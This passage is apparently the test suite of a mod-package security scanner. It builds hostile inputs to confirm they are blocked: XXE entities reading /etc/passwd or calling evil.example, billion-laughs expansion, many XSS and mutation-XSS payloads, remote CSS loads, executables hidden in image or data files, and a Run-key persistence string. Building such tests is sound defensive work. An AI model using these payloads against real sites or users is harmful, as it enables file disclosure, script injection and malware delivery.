    // Twenty thousand nested blocks: a recursive reader would overflow its stack.
    let depth = 20_000;
    let mut body = vec![0x00];
    body.extend([0x02, 0x40].repeat(depth));
    body.extend(vec![0x0B; depth + 1]);
    let mut code = leb128(1);
    code.extend(leb128(body.len() as u64));
    code.extend(body);
    let module = raw_module(&[(1, vec![1, 0x60, 0, 0]), (3, vec![1, 0]), (10, code)]);
    let (summary, findings) = avenue_scan::check_wasm("mod.wasm", &module, &WasmPolicy::default());
    assert!(summary.valid, "{findings:#?}");
    assert!(findings.iter().all(|finding| finding.code != "W001"), "{findings:#?}");
}

#[test]
fn type_floods_are_refused() {
    let count = 50_001;
    let mut types = leb128(count);
    types.extend([0x60, 0, 0].repeat(usize::try_from(count).expect("small")));
    let module = raw_module(&[(1, types)]);
    let found = wasm_findings(&module);
    assert!(found.contains(&("W020", Severity::Reject)), "{found:?}");
}

// --- Native binaries ----------------------------------------------------------------------------------------

/// An object file with these undefined (imported) and defined (exported) functions.
fn object_file(format: BinaryFormat, architecture: Architecture, imports: &[&str], exports: &[&str]) -> Vec<u8> {
    let mut object = Object::new(format, architecture, Endianness::Little);
    let text = object.section_id(StandardSection::Text);
    let offset = object.append_section_data(text, &[0xC3; 64], 16);
    let symbol = |name: &str, section| Symbol {
        name: name.as_bytes().to_vec(),
        value: if section == SymbolSection::Undefined { 0 } else { offset },
        size: 0,
        kind: SymbolKind::Text,
        scope: SymbolScope::Dynamic,
        weak: false,
        section,
        flags: SymbolFlags::None,
    };
    for name in exports {
        object.add_symbol(symbol(name, SymbolSection::Section(text)));
    }
    for name in imports {
        object.add_symbol(symbol(name, SymbolSection::Undefined));
    }
    object.write().expect("object written")
}

/// A 64-bit PE library whose import directory names these functions of these libraries.
fn pe_library(imports: &[(&str, &[&str])]) -> Vec<u8> {
    use object::pe;
    use object::write::pe::{NtHeaders, Writer};

    // Lay `.idata` out from its start: the descriptors, then each library's lookup and address tables, then the
    // hint/name entries and the library names.
    let mut cursor = (imports.len() + 1) * 20;
    let mut tables = Vec::new();
    for (_, names) in imports {
        let lookup = cursor;
        cursor += (names.len() + 1) * 8;
        let address = cursor;
        cursor += (names.len() + 1) * 8;
        tables.push((lookup, address));
    }
    let mut strings = Vec::new();
    for (library, names) in imports {
        let mut hints = Vec::new();
        for name in *names {
            hints.push(cursor);
            cursor += 2 + name.len() + 1;
            cursor += cursor % 2;
        }
        strings.push((cursor, hints));
        cursor += library.len() + 1;
        cursor += cursor % 2;
    }
    let size = cursor;

    let mut buffer = Vec::new();
    {
        let mut writer = Writer::new(true, 0x1000, 0x200, &mut buffer);
        writer.reserve_dos_header_and_stub();
        writer.reserve_nt_headers(16);
        writer.reserve_section_headers(2);
        let text = writer.reserve_text_section(16);
        let idata = writer.reserve_idata_section(small(size));
        let base = idata.virtual_address as usize;
        let rva = |offset: usize| small(base + offset);
        let mut data = vec![0u8; size];
        for (index, ((library, names), ((lookup, address), (name_at, hints)))) in
            imports.iter().zip(tables.iter().zip(&strings)).enumerate()
        {
            let descriptor = index * 20;
            data[descriptor..descriptor + 4].copy_from_slice(&rva(*lookup).to_le_bytes());
            data[descriptor + 12..descriptor + 16].copy_from_slice(&rva(*name_at).to_le_bytes());
            data[descriptor + 16..descriptor + 20].copy_from_slice(&rva(*address).to_le_bytes());
            for (slot, (name, hint)) in names.iter().zip(hints).enumerate() {
                let entry = u64::from(rva(*hint)).to_le_bytes();
                data[lookup + slot * 8..lookup + slot * 8 + 8].copy_from_slice(&entry);
                data[address + slot * 8..address + slot * 8 + 8].copy_from_slice(&entry);
                data[hint + 2..hint + 2 + name.len()].copy_from_slice(name.as_bytes());
            }
            data[*name_at..*name_at + library.len()].copy_from_slice(library.as_bytes());
        }
        writer.write_dos_header_and_stub().expect("dos header");
        writer.write_nt_headers(NtHeaders {
            machine: pe::IMAGE_FILE_MACHINE_AMD64,
            time_date_stamp: 0,
            characteristics: pe::IMAGE_FILE_EXECUTABLE_IMAGE | pe::IMAGE_FILE_LARGE_ADDRESS_AWARE | pe::IMAGE_FILE_DLL,
            major_linker_version: 14,
            minor_linker_version: 0,
            address_of_entry_point: text.virtual_address,
            image_base: 0x1_8000_0000,
            major_operating_system_version: 6,
            minor_operating_system_version: 0,
            major_image_version: 0,
            minor_image_version: 0,
            major_subsystem_version: 6,
            minor_subsystem_version: 0,
            subsystem: pe::IMAGE_SUBSYSTEM_WINDOWS_GUI,
            dll_characteristics: pe::IMAGE_DLLCHARACTERISTICS_NX_COMPAT,
            size_of_stack_reserve: 0x10_0000,
            size_of_stack_commit: 0x1000,
            size_of_heap_reserve: 0x10_0000,
            size_of_heap_commit: 0x1000,
        });
        writer.write_section_headers();
        writer.write_section(text.file_offset, &[0xC3; 16]);
        writer.write_section(idata.file_offset, &data);
    }
    buffer
}

/// A universal (fat) Mach-O holding these `(cpu type, cpu subtype, slice)` triples, slices page-aligned.
fn fat_macho(magic: u32, slices: &[(u32, u32, &[u8])]) -> Vec<u8> {
    let mut out = magic.to_be_bytes().to_vec();
    out.extend(small(slices.len()).to_be_bytes());
    let mut offset = 4096usize;
    let mut layout = Vec::new();
    for (cpu, subtype, bytes) in slices {
        out.extend(cpu.to_be_bytes());
        out.extend(subtype.to_be_bytes());
        out.extend(small(offset).to_be_bytes());
        out.extend(small(bytes.len()).to_be_bytes());
        out.extend(12u32.to_be_bytes());
        layout.push(offset);
        offset = (offset + bytes.len()).next_multiple_of(4096);
    }
    for ((_, _, bytes), at) in slices.iter().zip(layout) {
        out.resize(at, 0);
        out.extend(*bytes);
    }
    out
}

const CPU_X86_64: (u32, u32) = (0x0100_0007, 3);
const CPU_ARM64: (u32, u32) = (0x0100_000C, 0);

/// A native mod is never approved and never blocked for being native: it goes to the owner with a dossier.
fn assert_sent_to_owner(report: &ScanReport) {
    assert_eq!(report.verdict, Verdict::ManualReviewRequired, "{:#?}", report.findings);
    assert!(report.requires_owner_review);
    assert!(report.has("N000"));
    assert_eq!(report.at_least(Severity::Reject).count(), 0, "{:#?}", report.findings);
}

fn risky(binary: &avenue_scan::BinaryDossier, category: RiskCategory) -> Vec<String> {
    binary.imports_by_risk.get(&category).cloned().unwrap_or_default()
}

#[test]
fn truncated_native_headers_are_handled() {
    let mut pe_stub = b"MZ".to_vec();
    pe_stub.resize(0x40, 0);
    pe_stub[0x3C] = 0x40;
    pe_stub.extend(b"PE\0\0\x64\x86");
    let stubs: [&[u8]; 5] = [
        b"\x7fELF\x02\x01\x01",
        &[0xCF, 0xFA, 0xED, 0xFE, 0x07, 0x00],
        &[0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 1],
        &[0xFE, 0xED, 0xFA, 0xCE],
        &pe_stub,
    ];
    for stub in stubs {
        assert_blocked(&scan(&content_package(&[("lib/x.so", stub)])), "X001");
        let report = scan(&native_package(&[("lib/x.so", stub)]));
        assert_sent_to_owner(&report);
        assert!(report.has("N002"), "{:#?}", report.findings);
    }
}

#[test]
fn every_truncation_of_a_real_binary_is_handled() {
    let elf = object_file(BinaryFormat::Elf, Architecture::X86_64, &["system"], &["run"]);
    let macho = object_file(BinaryFormat::MachO, Architecture::Aarch64, &["popen"], &["run"]);
    let pe = pe_library(&[("KERNEL32.dll", &["WinExec"])]);
    let fat = fat_macho(0xCAFE_BABE, &[(CPU_ARM64.0, CPU_ARM64.1, &macho)]);
    for binary in [&elf, &macho, &pe, &fat] {
        let step = (binary.len() / 48).max(1);
        for cut in (0..binary.len()).step_by(step) {
            let (dossier, findings) = avenue_scan::native_dossier("lib/x.bin", &binary[..cut]);
            assert!(findings.iter().any(|finding| finding.code == "N001"), "cut {cut}: {findings:#?}");
            assert_eq!(dossier.size, cut as u64);
        }
    }
}

#[test]
fn fat_mach_o_slices_each_get_a_dossier() {
    let intel = object_file(BinaryFormat::MachO, Architecture::X86_64, &["system"], &["mod_entry"]);
    let arm = object_file(BinaryFormat::MachO, Architecture::Aarch64, &["socket", "connect"], &["mod_entry"]);
    let fat = fat_macho(0xCAFE_BABE, &[(CPU_X86_64.0, CPU_X86_64.1, &intel), (CPU_ARM64.0, CPU_ARM64.1, &arm)]);
    let report = scan(&native_package(&[("lib/libdemo.dylib", &fat)]));
    assert_sent_to_owner(&report);
    let binary = &report.native_dossier.as_ref().expect("dossier").binaries[0];
    assert_eq!(binary.slices.len(), 2, "{binary:#?}");
    assert!(binary.slices.iter().any(|slice| !risky(slice, RiskCategory::ProcessExec).is_empty()), "{binary:#?}");
    assert!(binary.slices.iter().any(|slice| !risky(slice, RiskCategory::Network).is_empty()), "{binary:#?}");
    assert!(report.has("N003"));

    assert_blocked(&scan(&content_package(&[("lib/libdemo.dylib", &fat)])), "X001");
}

#[test]
fn fat_headers_with_impossible_slices_are_handled() {
    let mut bogus = 0xCAFE_BABEu32.to_be_bytes().to_vec();
    bogus.extend(2u32.to_be_bytes());
    for (offset, size) in [(0xFFFF_FF00u32, 0xFFFFu32), (8, u32::MAX)] {
        bogus.extend(CPU_X86_64.0.to_be_bytes());
        bogus.extend(CPU_X86_64.1.to_be_bytes());
        bogus.extend(offset.to_be_bytes());
        bogus.extend(size.to_be_bytes());
        bogus.extend(12u32.to_be_bytes());
    }
    assert_sent_to_owner(&scan(&native_package(&[("lib/libdemo.dylib", &bogus)])));
    assert_blocked(&scan(&content_package(&[("lib/libdemo.dylib", &bogus)])), "X001");
}

#[test]
fn a_byte_swapped_fat_header_cannot_hide_its_slices() {
    // No loader runs a fat header in the wrong byte order, but the Mach-O inside it is a program all the same.
    let macho = object_file(BinaryFormat::MachO, Architecture::X86_64, &["system"], &["run"]);
    let swapped = fat_macho(0xBEBA_FECA, &[(CPU_X86_64.0.swap_bytes(), CPU_X86_64.1.swap_bytes(), &macho)]);
    assert_blocked(&scan(&content_package(&[("data/blob.bin", &swapped)])), "X002");
}

#[test]
fn java_classes_are_refused() {
    let mut class = vec![0xCA, 0xFE, 0xBA, 0xBE, 0x00, 0x00, 0x00, 0x34];
    class.extend([0; 32]);
    assert_blocked(&scan(&content_package(&[("data/Main.class", &class)])), "X001");
    assert_blocked(&scan(&content_package(&[("data/blob.bin", &class)])), "X001");
}

#[test]
fn programs_disguised_as_pictures_and_data_are_refused() {
    let pe = pe_library(&[("KERNEL32.dll", &["CreateProcessW"])]);
    let elf = object_file(BinaryFormat::Elf, Architecture::Aarch64, &["execve"], &["run"]);
    for name in ["ui/icon.png", "lots/road.dat", "ui/theme.css", "fonts/a.ttf"] {
        assert_blocked(&scan(&content_package(&[(name, &pe)])), "X001");
        assert_blocked(&scan(&content_package(&[(name, &elf)])), "X001");
    }
    let disguised = scan(&native_package(&[("ui/icon.png", &pe)]));
    assert_sent_to_owner(&disguised);
    assert!(disguised.with_code("X003").any(|finding| finding.severity == Severity::Review));
}

#[test]
fn programs_appended_to_pictures_are_found() {
    let pe = pe_library(&[("KERNEL32.dll", &["WinExec"])]);
    let mut png = b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR".to_vec();
    png.extend([0; 64]);
    png.extend(&pe);
    assert_blocked(&scan(&content_package(&[("ui/icon.png", &png)])), "X002");
}

#[test]
fn text_that_starts_like_a_program_is_not_one() {
    let report = scan(&content_package(&[("notes.txt", b"MZ is how this note starts, and PE\0\0 follows")]));
    assert_clean(&report);
}

#[test]
fn risky_pe_imports_are_sorted_by_risk() {
    let pe = pe_library(&[
        ("KERNEL32.dll", &["CreateProcessA", "WinExec", "VirtualAlloc", "LoadLibraryW"]),
        ("WS2_32.dll", &["socket", "connect"]),
        ("ADVAPI32.dll", &["RegOpenKeyExW"]),
    ]);
    let (binary, findings) = avenue_scan::native_dossier("bin/demo.dll", &pe);
    assert_eq!(risky(&binary, RiskCategory::ProcessExec), vec!["CreateProcessA", "WinExec"]);
    assert_eq!(risky(&binary, RiskCategory::DynamicLoad), vec!["LoadLibraryW", "VirtualAlloc"]);
    assert_eq!(risky(&binary, RiskCategory::Network), vec!["connect", "socket"]);
    assert_eq!(risky(&binary, RiskCategory::RegistryOs), vec!["RegOpenKeyExW"]);
    assert!(findings.iter().any(|finding| finding.code == "N003"));
}

#[test]
fn risky_elf_imports_are_sorted_by_risk() {
    let elf = object_file(
        BinaryFormat::Elf,
        Architecture::X86_64,
        &["popen", "system", "socket", "connect", "dlopen", "mprotect"],
        &["mod_entry"],
    );
    let (binary, _) = avenue_scan::native_dossier("lib/libdemo.so", &elf);
    assert_eq!(risky(&binary, RiskCategory::ProcessExec), vec!["popen", "system"]);
    assert_eq!(risky(&binary, RiskCategory::Network), vec!["connect", "socket"]);
    assert!(risky(&binary, RiskCategory::DynamicLoad).iter().any(|name| name == "dlopen"));
}

#[test]
fn decorated_import_names_are_sorted_by_risk() {
    // Linkers decorate names: Apple variant suffixes (`$UNIX2003`), the Windows import-table prefix (`__imp_`)
    // and stdcall argument sizes (`@8`). The decoration must not hide the function.
    let macho = object_file(BinaryFormat::MachO, Architecture::X86_64, &["popen$UNIX2003", "connect$NOCANCEL"], &[]);
    let (binary, _) = avenue_scan::native_dossier("lib/libdemo.dylib", &macho);
    assert_eq!(risky(&binary, RiskCategory::ProcessExec).len(), 1, "{binary:#?}");
    assert_eq!(risky(&binary, RiskCategory::Network).len(), 1, "{binary:#?}");

    let coff = object_file(
        BinaryFormat::Coff,
        Architecture::X86_64,
        &["__imp_CreateProcessW", "__imp__WinExec@8", "__imp_LoadLibraryA"],
        &[],
    );
    let (binary, _) = avenue_scan::native_dossier("lib/demo.obj", &coff);
    assert_eq!(risky(&binary, RiskCategory::ProcessExec).len(), 2, "{binary:#?}");
    assert_eq!(risky(&binary, RiskCategory::DynamicLoad).len(), 1, "{binary:#?}");
}

#[test]
fn a_benign_native_library_has_no_risky_imports() {
    let elf = object_file(BinaryFormat::Elf, Architecture::X86_64, &["malloc", "free", "memcpy"], &["mod_entry"]);
    let report = scan(&native_package(&[("lib/libdemo.so", &elf)]));
    assert_sent_to_owner(&report);
    assert!(!report.has("N003"), "{:#?}", report.findings);
    let binary = &report.native_dossier.as_ref().expect("dossier").binaries[0];
    assert!(binary.imports_by_risk.is_empty(), "{binary:#?}");
}

#[test]
fn registry_keys_in_a_binary_are_reported() {
    let mut pe = pe_library(&[("KERNEL32.dll", &["Sleep"])]);
    pe.extend(b"\0HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\0");
    let (_, findings) = avenue_scan::native_dossier("bin/demo.dll", &pe);
    assert!(findings.iter().any(|finding| finding.code == "N008"), "{findings:#?}");
}

#[test]
fn native_code_in_a_wasm_mod_is_refused() {
    let elf = object_file(BinaryFormat::Elf, Architecture::X86_64, &[], &["run"]);
    let module = wasm_module(HOST_LOG, "");
    let manifest = manifest("wasm", &format!("[wasm]\nsha256 = \"{}\"\n", hex(&Sha256::digest(&module))));
    let report = scan(&package(&[("mod.toml", manifest.as_bytes()), ("mod.wasm", &module), ("lib/x.so", &elf)]));
    assert_blocked(&report, "X001");
}

// --- Markup -------------------------------------------------------------------------------------------------

/// Scans one markup file in a content package. The package is stored, not deflated: repetitive attack text
/// would otherwise trip the compression-ratio rule before the markup rule under test.
fn markup(name: &str, text: &[u8]) -> ScanReport {
    let manifest = manifest("content", "");
    scan(&stored_package(&[("mod.toml", manifest.as_bytes()), (name, text)]))
}

const SVG_OPEN: &str = r#"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">"#;

#[test]
fn external_entities_of_every_shape_are_refused() {
    for dtd in [
        r#"<!ENTITY x SYSTEM "file:///etc/passwd">"#,
        r#"<!ENTITY x PUBLIC "-//x//EN" "http://evil.example/x.dtd">"#,
        r#"<!ENTITY % x SYSTEM "http://evil.example/x.dtd">"#,
        r"<!ENTITY x SYSTEM 'file:///etc/passwd' NDATA png>",
    ] {
        let svg = format!(r#"<?xml version="1.0"?><!DOCTYPE svg [{dtd}]>{SVG_OPEN}<text>&x;</text></svg>"#);
        assert_blocked(&markup("ui/icon.svg", svg.as_bytes()), "T032");
    }
}

#[test]
fn a_gt_inside_an_entity_value_cannot_hide_a_nested_entity() {
    // The value ends at its closing quote, not at the first `>`: what follows is still inside the declaration.
    for value in [r#""x>&a;&a;&a;&a;&a;&a;&a;&a;""#, "'x>&a;&a;&a;&a;&a;&a;&a;&a;'"] {
        let svg =
            format!(r#"<!DOCTYPE svg [<!ENTITY a "lol"><!ENTITY b {value}>]>{SVG_OPEN}<text>&b;&b;&b;</text></svg>"#);
        assert_blocked(&markup("ui/icon.svg", svg.as_bytes()), "T032");
    }
}

#[test]
fn billion_laughs_is_refused() {
    let mut dtd = String::from(r#"<!ENTITY lol "lol">"#);
    let mut previous = String::from("lol");
    for level in 1..10 {
        let name = format!("lol{level}");
        write!(dtd, r#"<!ENTITY {name} "{}">"#, format!("&{previous};").repeat(10)).expect("string");
        previous = name;
    }
    let svg = format!(r#"<?xml version="1.0"?><!DOCTYPE svg [{dtd}]>{SVG_OPEN}<text>&{previous};</text></svg>"#);
    assert_blocked(&markup("ui/icon.svg", svg.as_bytes()), "T032");
}

#[test]
fn a_plain_entity_referenced_too_often_is_refused() {
    // No entity refers to another, yet sixty-four references to a 64 KiB value expand a small file to 4 MiB.
    let value = "A".repeat(64 << 10);
    let uses = "&big;".repeat(64);
    let in_text =
        format!(r#"<!DOCTYPE svg [<!ENTITY big "{value}">]>{SVG_OPEN}<text>{uses}</text></svg>"#).into_bytes();
    assert_blocked(&markup("ui/icon.svg", &in_text), "T032");
    let in_attribute =
        format!(r#"<!DOCTYPE svg [<!ENTITY big "{value}">]>{SVG_OPEN}<g id="{uses}"/></svg>"#).into_bytes();
    assert_blocked(&markup("ui/icon.svg", &in_attribute), "T032");
}

#[test]
fn the_entity_declaration_limit_is_exact() {
    let declarations = |count: usize| {
        let dtd = (0..count).fold(String::new(), |mut dtd, i| {
            write!(dtd, r#"<!ENTITY e{i} "v">"#).expect("string");
            dtd
        });
        format!("<!DOCTYPE svg [{dtd}]>{SVG_OPEN}<text>&e0;</text></svg>")
    };
    assert_clean(&markup("ui/icon.svg", declarations(64).as_bytes()));
    assert_blocked(&markup("ui/icon.svg", declarations(65).as_bytes()), "T032");
}

#[test]
fn drawing_program_entities_pass() {
    let svg = r##"<?xml version="1.0" encoding="utf-8"?>
<!-- Generator: a drawing program -->
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [
	<!ENTITY ns_extend "http://ns.adobe.com/Extensibility/1.0/">
	<!ENTITY ns_ai "http://ns.adobe.com/AdobeIllustrator/10.0/">
	<!ENTITY ns_graphs "http://ns.adobe.com/Graphs/1.0/">
	<!ENTITY ns_svg "http://www.w3.org/2000/svg">
	<!ENTITY ns_xlink "http://www.w3.org/1999/xlink">
	<!-- a comment > with a bracket ] inside -->
	<!ELEMENT note (#PCDATA)>
]>
<svg version="1.1" xmlns:x="&ns_extend;" xmlns:i="&ns_ai;" xmlns:graph="&ns_graphs;"
	 xmlns="&ns_svg;" xmlns:xlink="&ns_xlink;" width="16" height="16" viewBox="0 0 16 16">
<rect width="16" height="16" fill="#336699"/>
</svg>"##;
    assert_clean(&markup("ui/icon.svg", svg.as_bytes()));
}

#[test]
fn svg_script_vectors_are_refused() {
    for (body, code) in [
        ("<script>alert(1)</script>", "T001"),
        (r#"<g onload="alert(1)"/>"#, "T007"),
        (r#"<a xlink:href="javascript:alert(1)"><text>x</text></a>"#, "T008"),
        (r#"<a href=" &#x6A;avascript:alert(1)"><text>x</text></a>"#, "T008"),
        (r#"<set attributeName="onmouseover" to="alert(1)"/>"#, "T031"),
        (r#"<animate attributeName="xlink:href" values="javascript:alert(1)"/>"#, "T031"),
        (r#"<foreignObject><div xmlns="http://www.w3.org/1999/xhtml">x</div></foreignObject>"#, "T030"),
        (r#"<style>@import url("https://evil.example/x.css");</style>"#, "T020"),
        (r#"<use xlink:href="https://evil.example/sprite.svg#a"/>"#, "T010"),
        (
            r#"<handler xmlns:ev="http://www.w3.org/2001/xml-events" ev:event="load" type="text/javascript">alert(1)</handler>"#,
            "T001",
        ),
    ] {
        let svg = format!("{SVG_OPEN}{body}</svg>");
        assert_blocked(&markup("ui/icon.svg", svg.as_bytes()), code);
    }
    let css_url = format!(r#"{SVG_OPEN}<rect style="fill:url('javascript:alert(1)')"/></svg>"#);
    assert_eq!(markup("ui/icon.svg", css_url.as_bytes()).verdict, Verdict::Blocked);
}

#[test]
fn html_script_vectors_are_refused() {
    for (html, code) in [
        (r#"<a href="JaVaScRiPt:alert(1)">x</a>"#, "T008"),
        ("<a href=\" jav&#x09;ascript:alert(1)\">x</a>", "T008"),
        (r#"<object data="panel.swf"></object>"#, "T002"),
        (r#"<embed src="panel.swf">"#, "T002"),
        (r#"<iframe srcdoc="<script>alert(1)</script>"></iframe>"#, "T002"),
        ("<svg><foreignObject><p>x</p></foreignObject></svg>", "T030"),
        (r#"<meta http-equiv="refresh" content="0;url=javascript:alert(1)">"#, "T004"),
        (r#"<base href="javascript:/a/-alert(1)///">"#, "T005"),
        (r#"<form><button formaction="javascript:alert(1)">x</button></form>"#, "T003"),
        ("<template><img src=x onerror=alert(1)></template>", "T007"),
        ("<!--[if gte IE 4]><script>alert(1)</script><![endif]-->", "T001"),
        ("<noscript><style></noscript><img src=x onerror=alert(1)></style></noscript>", "T007"),
        ("<style>@import url(https://evil.example/x.css);</style>", "T020"),
        (r#"<div style="background:url(https://evil.example/p.png)">x</div>"#, "T021"),
        // Namespace confusion: the first parse leaves the `<img>` as style text, a parse of the serialized tree
        // makes it an element.
        ("<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>", "T007"),
        ("<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>", "T007"),
        (r#"<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">"#, "T007"),
    ] {
        assert_blocked(&markup("ui/panel.html", html.as_bytes()), code);
    }
}

#[test]
fn css_script_urls_are_refused() {
    for css in [
        &b".a { background: url(\"javascript:alert(1)\"); }"[..],
        b".a { background: url('java\\script:alert(1)'); }",
        b".a { background-image: image-set(url(https://evil.example/a.png) 1x); }",
        b".a { cursor: url(\"//evil.example/c.cur\"), auto; }",
        b"@font-face { font-family: x; src: url(https://evil.example/f.woff2); }",
    ] {
        assert_eq!(markup("ui/theme.css", css).verdict, Verdict::Blocked, "{}", String::from_utf8_lossy(css));
    }
}

#[test]
fn utf16_payloads_are_seen_through() {
    let utf16 = |text: &str, big_endian: bool| {
        let mut bytes = if big_endian { vec![0xFE, 0xFF] } else { vec![0xFF, 0xFE] };
        for unit in text.encode_utf16() {
            bytes.extend(if big_endian { unit.to_be_bytes() } else { unit.to_le_bytes() });
        }
        bytes
    };
    let html = markup("ui/panel.html", &utf16("<img src=x onerror=alert(1)>", true));
    assert_blocked(&html, "T007");
    assert!(html.has("T013"));
    let svg = markup("ui/icon.svg", &utf16(&format!("{SVG_OPEN}<script>alert(1)</script></svg>"), false));
    assert_blocked(&svg, "T001");
    assert!(svg.has("T013"));

    let mut bom = b"\xEF\xBB\xBF".to_vec();
    bom.extend(b"<script>alert(1)</script>");
    assert_blocked(&markup("ui/panel.html", &bom), "T001");
}

#[test]
fn deep_html_nesting_is_refused() {
    assert_blocked(&markup("ui/panel.html", "<div>".repeat(5_000).as_bytes()), "T035");
    assert_blocked(&markup("ui/panel.html", "<template>".repeat(2_000).as_bytes()), "T035");
    assert_blocked(&markup("ui/panel.html", "<table><tr><td>".repeat(2_000).as_bytes()), "T035");
}

#[test]
fn deep_nesting_in_broken_svg_is_refused() {
    // Not well-formed XML, so the SVG is read the HTML way: the depth bound must hold there too.
    let svg = format!("{SVG_OPEN}{}<", "<g>".repeat(5_000));
    let report = markup("ui/icon.svg", svg.as_bytes());
    assert!(report.has("T034"));
    assert_blocked(&report, "T035");
}

#[test]
fn deep_nesting_does_not_stall_the_scan() {
    // About a megabyte each. The parser's work grows with the square of the elements left open, so an unbounded
    // parse of a nesting pattern takes minutes. The other patterns close what they open and stay shallow.
    for (pattern, nests) in [
        ("<div>", true),
        ("<a><div>", true),
        ("<span><i>", true),
        ("<svg><g>", true),
        ("<b><div></b>", true),
        ("<ul><li>", true),
        ("<b><p>", false),
        ("<select><option>", false),
        ("<font><table>", false),
    ] {
        let text = pattern.repeat((1 << 20) / pattern.len());
        let started = Instant::now();
        let report = markup("ui/panel.html", text.as_bytes());
        assert!(started.elapsed() < Duration::from_secs(30), "{pattern}: {:?}", started.elapsed());
        if nests {
            assert_blocked(&report, "T035");
        } else {
            assert!(!report.has("T035"), "{pattern}: {:#?}", report.findings);
        }
    }
}

#[test]
fn deep_but_well_formed_svg_is_parsed_without_recursion() {
    let svg = format!("{SVG_OPEN}{}{}</svg>", "<g>".repeat(50_000), "</g>".repeat(50_000));
    assert_clean(&markup("ui/icon.svg", svg.as_bytes()));
}

#[test]
fn xslt_style_sheets_need_review() {
    let svg = format!(r#"<?xml-stylesheet type="text/xsl" href="t.xsl"?>{SVG_OPEN}</svg>"#);
    assert_review(&markup("ui/icon.svg", svg.as_bytes()), "T033");
}

/// This many links, each to a different script URL, so no two findings are identical.
fn script_links(count: usize) -> String {
    (0..count).fold(String::new(), |mut html, i| {
        write!(html, r#"<a href="javascript:alert({i})">x</a>"#).expect("string");
        html
    })
}

#[test]
fn markup_findings_per_file_are_capped() {
    let html = script_links(300);
    let report = markup("ui/panel.html", html.as_bytes());
    assert_blocked(&report, "T099");
    let in_file = report.findings.iter().filter(|finding| finding.path == "ui/panel.html").count();
    assert!(in_file <= 101, "{in_file} findings recorded for one file");
}

#[test]
fn the_report_is_capped_and_summed_up() {
    let html = script_links(150);
    let files: Vec<String> = (0..30).map(|i| format!("ui/panel{i}.html")).collect();
    let manifest = manifest("content", "");
    let mut refs: Vec<(&str, &[u8])> = vec![("mod.toml", manifest.as_bytes())];
    refs.extend(files.iter().map(|name| (name.as_str(), html.as_bytes())));
    let report = scan(&stored_package(&refs));
    assert_blocked(&report, "Z999");
    assert_eq!(report.findings.len(), MAX_FINDINGS + 1);
}

// --- DBPF payloads ------------------------------------------------------------------------------------------

/// A DBPF 1.0 header with this index entry count, offset and size.
fn dbpf_header(count: u32, offset: u32, size: u32) -> Vec<u8> {
    let mut header = vec![0u8; 96];
    header[..4].copy_from_slice(b"DBPF");
    header[4..8].copy_from_slice(&1u32.to_le_bytes());
    header[32..36].copy_from_slice(&7u32.to_le_bytes());
    header[36..40].copy_from_slice(&count.to_le_bytes());
    header[40..44].copy_from_slice(&offset.to_le_bytes());
    header[44..48].copy_from_slice(&size.to_le_bytes());
    header
}

/// A well-formed DBPF with one 16-byte resource.
fn dbpf_file() -> Vec<u8> {
    let mut bytes = dbpf_header(1, 112, 20);
    bytes.extend([0x5A; 16]);
    for field in [0x6534_284A_u32, 0xA8FB_D372, 0x0000_0001, 96, 16] {
        bytes.extend(field.to_le_bytes());
    }
    bytes
}

#[test]
fn files_named_as_dbpf_must_be_dbpf() {
    for bytes in [&b""[..], b"DBP", b"garbage that is not a package", &[0u8; 96]] {
        assert_blocked(&scan(&content_package(&[("lots/road.dat", bytes)])), "X006");
    }
    for name in ["lots/a.sc4lot", "lots/a.sc4desc", "lots/a.sc4model", "a.SC4", "lots/A.DAT"] {
        assert_blocked(&scan(&content_package(&[(name, b"<script>alert(1)</script>")])), "X006");
    }
}

#[test]
fn hostile_dbpf_headers_do_not_panic_the_scan() {
    // The scan reads only the magic of a DBPF; its index is the game's DBPF reader to bound. Lying headers must
    // still end in a report, never a panic or an allocation sized from the header.
    for bytes in [
        b"DBPF".to_vec(),
        dbpf_header(u32::MAX, u32::MAX, u32::MAX),
        dbpf_header(1, 0xFFFF_FFF0, 20),
        dbpf_header(0x1000_0000, 96, 0),
        {
            let mut overlapping = dbpf_header(1, 0, 96);
            overlapping.extend([0; 20]);
            overlapping
        },
    ] {
        let report = scan(&content_package(&[("lots/road.dat", &bytes)]));
        assert_eq!(report.verdict, Verdict::Clean, "{:#?}", report.findings);
        assert_eq!(report.files.iter().find(|file| file.path == "lots/road.dat").expect("listed").detected, "dbpf");
    }
}

#[test]
fn programs_smuggled_inside_a_dbpf_are_found() {
    let elf = object_file(BinaryFormat::Elf, Architecture::X86_64, &["system"], &["run"]);
    let pe = pe_library(&[("KERNEL32.dll", &["WinExec"])]);
    for program in [&elf, &pe] {
        let mut carrier = dbpf_file();
        carrier.extend(program);
        assert_blocked(&scan(&content_package(&[("lots/road.dat", &carrier)])), "X002");
    }
    let mut zipped = dbpf_file();
    zipped.extend(package(&[("run.sh", b"#!/bin/sh\n")]));
    assert_blocked(&scan(&content_package(&[("lots/road.dat", &zipped)])), "A001");
}

#[test]
fn dbpf_magic_under_a_picture_name_is_refused() {
    assert_blocked(&scan(&content_package(&[("ui/icon.png", &dbpf_file())])), "X004");
}

// --- Manifests ----------------------------------------------------------------------------------------------

fn with_manifest(manifest: &[u8]) -> ScanReport {
    scan(&stored_package(&[("mod.toml", manifest), ("ui/theme.css", b"a{}")]))
}

#[test]
fn oversized_manifests_are_refused() {
    let padding = format!("description = \"{}\"\n", "a".repeat(70_000));
    assert_blocked(&with_manifest(manifest("content", &padding).as_bytes()), "S002");
    let comment = format!("# {}\n", "x".repeat(4 << 20));
    assert_blocked(&with_manifest(manifest("content", &comment).as_bytes()), "S002");
}

#[test]
fn garbage_manifests_are_refused() {
    assert_blocked(&with_manifest(b"id = \"\xff\xfe\"\n"), "S002");
    assert_blocked(&with_manifest(b"id = \n"), "S002");
    assert_blocked(&with_manifest(b"\0\0\0\0"), "S002");
    let empty = with_manifest(b"");
    assert_eq!(empty.verdict, Verdict::Blocked, "{:#?}", empty.findings);
    let nested = format!("a = {}{}\n", "[".repeat(30_000), "]".repeat(30_000));
